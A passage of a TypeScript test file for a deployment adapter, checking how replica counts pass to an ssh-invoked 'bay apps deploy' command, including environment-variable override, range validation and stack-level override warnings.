    context({ options: { host: "deploy@bay.example.com", ...options } });

  const member = (stackReplicas?: number) =>
    JSON.stringify([
      {
        name: "crm.api",
        env: "production",
        release: "r-1",
        stack: "crm",
        service: "api",
        serviceKind: "app",
        stackApp: "demo",
        ...(stackReplicas ? { stackReplicas } : {}),
      },
    ]);

  const warningsOf = (alepha: { events: Alepha["events"] }) => {
    const warnings: string[] = [];
    alepha.events.on("log:entry", (e) => {
      if (e.entry.level === "WARN") {
        warnings.push(e.entry.message);
      }
    });
    return warnings;
  };

  afterEach(() => {
    delete process.env.BAY_REPLICAS;
  });

  it("forwards the environment's count as --replicas", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(withReplicas({ replicas: 3 }), run);

    expect(shell.wasCalled(`${DEPLOY} --replicas 3`)).toBe(true);
  });

  it("sends no --replicas when none is set, keeping the count the app runs at", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(withReplicas({}), run);

    expect(shell.wasCalled(DEPLOY)).toBe(true);
    expect(shell.wasCalledMatching(/--replicas/)).toBe(false);
  });

  it("takes $BAY_REPLICAS over the config", async () => {
    process.env.BAY_REPLICAS = "4";
    const { adapter, shell } = await setup();

    await adapter.deploy(withReplicas({ replicas: 2 }), run);

    expect(shell.wasCalled(`${DEPLOY} --replicas 4`)).toBe(true);
  });

  it("refuses a $BAY_REPLICAS out of range before anything runs", async () => {
    process.env.BAY_REPLICAS = "40";
    const { adapter, shell } = await setup();

    await expect(adapter.deploy(withReplicas({}), run)).rejects.toThrow(
      /\$BAY_REPLICAS must be an integer from 1 to 32, not "40"/,
    );
    expect(shell.calls).toHaveLength(0);
  });

  it("passes the count to a stack's app service whose compose file sets none", async () => {
    const { adapter, shell } = await setup();
    shell.configure({ outputs: { [LIST]: member() } });

    await adapter.deploy(withReplicas({ stack: "crm", replicas: 3 }), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps deploy - --name crm.api --env production --json --replicas 3",
      ),
    ).toBe(true);
  });

  it("lets x-lore.replicas win in a stack, warning when the counts differ", async () => {
    const { alepha, adapter, shell } = await setup();
    shell.configure({ outputs: { [LIST]: member(2) } });
    const warnings = warningsOf(alepha);

    await adapter.deploy(withReplicas({ stack: "crm", replicas: 3 }), run);

    expect(shell.wasCalledMatching(/--replicas/)).toBe(false);
    expect(warnings.join("\n")).toMatch(
      /Not passing replicas 3: crm\/production\/api sets x-lore\.replicas 2/,
    );
  });

  it("says nothing when the stack's count is the one asked for", async () => {
    const { alepha, adapter, shell } = await setup();
    shell.configure({ outputs: { [LIST]: member(3) } });
    const warnings = warningsOf(alepha);

    await adapter.deploy(withReplicas({ stack: "crm", replicas: 3 }), run);

    expect(shell.wasCalledMatching(/--replicas/)).toBe(false);
    expect(warnings.join("\n")).not.toMatch(/replicas/);
  });

  it("refuses an out-of-range count in the config", () => {
    expect(
      bayEnvironmentOptionsSchema.safeParse({
        host: "deploy@bay.example.com",
        replicas: 33,
      }).success,
    ).toBe(false);
  });
});
